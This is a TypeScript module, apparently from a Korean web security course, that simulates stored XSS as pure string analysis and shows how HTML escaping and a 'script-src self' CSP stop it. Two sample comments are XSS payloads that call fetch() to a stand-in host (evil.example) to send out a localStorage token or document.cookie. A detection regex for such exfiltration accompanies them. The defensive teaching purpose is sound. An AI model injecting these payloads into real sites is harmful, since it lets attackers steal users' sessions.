/**
 * 6-21 공격 실습 ② XSS (Week06 p.40).
 * 댓글 글자가 HTML에 어떻게 들어가고, 브라우저가 그것을 '코드'로 실행할지 문자열만 보고 판정한다.
 * 완전한 가짜 시뮬레이션이다. 어떤 문자열도 실제 HTML로 넣거나 실행하지 않는다.
 */

/** p.40 공격 예시 (강의자료 그대로, 줄바꿈만 합침) */
export const PAYLOAD = `<img src=x onerror="fetch('https://evil.example/steal?c=' + localStorage.getItem('token'))">`

export const SAMPLES = [
  // 보충: 일반 댓글 예시
  { id: 'normal', label: '일반 댓글', text: '좋은 강의 감사합니다 <3' },
  { id: 'lecture', label: '강의자료 공격', text: PAYLOAD },
  // 보충: <script> 태그 예시
  { id: 'script', label: '<script>', text: `<script>fetch('https://evil.example/steal?c=' + document.cookie)</script>` },
] as const

/** 출력 이스케이프: < > " ' &를 HTML 엔티티로 (React · Jinja2 기본 동작) */
export function escapeHtml(s: string): string {
  return s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;').replace(/'/g, '&#39;')
}

export type XssVector = { kind: 'script' | 'handler' | 'js-url'; text: string; /** CSP script-src 'self'가 허용하는가 */ allowedBySelf: boolean }

/** HTML 문자열에서 브라우저가 스크립트로 실행할 부분을 찾는다 (실행하지 않고 글자만 본다) */
export function findVectors(html: string): XssVector[] {
  const out: XssVector[] = []
  for (const m of html.matchAll(/<script\b([^>]*)>/gi)) {
    const src = /\bsrc\s*=\s*["']?([^"'\s>]+)/i.exec(m[1])?.[1]
    // 같은 출처의 파일(/로 시작하는 경로)만 'self'로 허용된다
    out.push({ kind: 'script', text: m[0], allowedBySelf: !!src && src.startsWith('/') && !src.startsWith('//') })
  }
  for (const m of html.matchAll(/<[a-z][^>]*?\s(on[a-z]+)\s*=/gi)) out.push({ kind: 'handler', text: m[1], allowedBySelf: false })
  for (const m of html.matchAll(/<[a-z][^>]*?(href|src)\s*=\s*["']?\s*javascript:/gi)) out.push({ kind: 'js-url', text: `${m[1]}=javascript:`, allowedBySelf: false })
  return out
}

export type XssDefense = { escape: boolean; csp: boolean }
export type XssVerdict = 'text' | 'executed' | 'blocked'
export type XssResult = {
  /** 서버가 페이지에 넣은 HTML (글자로만 보여 준다) */
  html: string
  verdict: XssVerdict
  vectors: XssVector[]
  /** 실행됐다면 토큰 · 쿠키를 밖으로 보내는 코드인가 */
  exfil: boolean
  reason: string
}

export const CSP_HEADER = "Content-Security-Policy: script-src 'self'"

/** 댓글 하나를 페이지에 넣었을 때의 결과 */
export function renderComment(text: string, d: XssDefense): XssResult {
  const html = d.escape ? escapeHtml(text) : text
  const vectors = findVectors(html)
  const exfil = /fetch|steal|localStorage|document\.cookie|location/i.test(text)
  if (vectors.length === 0) return { html, verdict: 'text', vectors, exfil: false, reason: d.escape ? '이스케이프 → 글자로만 표시' : '실행할 코드가 없음' }
  if (d.csp && vectors.every((v) => !v.allowedBySelf)) return { html, verdict: 'blocked', vectors, exfil: false, reason: 'CSP: 허용되지 않은 스크립트 차단' }
  const what = vectors[0].kind === 'script' ? '<script> 실행' : vectors[0].kind === 'handler' ? `${vectors[0].text} 실행` : 'javascript: 실행'
  return { html, verdict: 'executed', vectors, exfil, reason: `${what} → 공격자 코드가 돈다` }
}
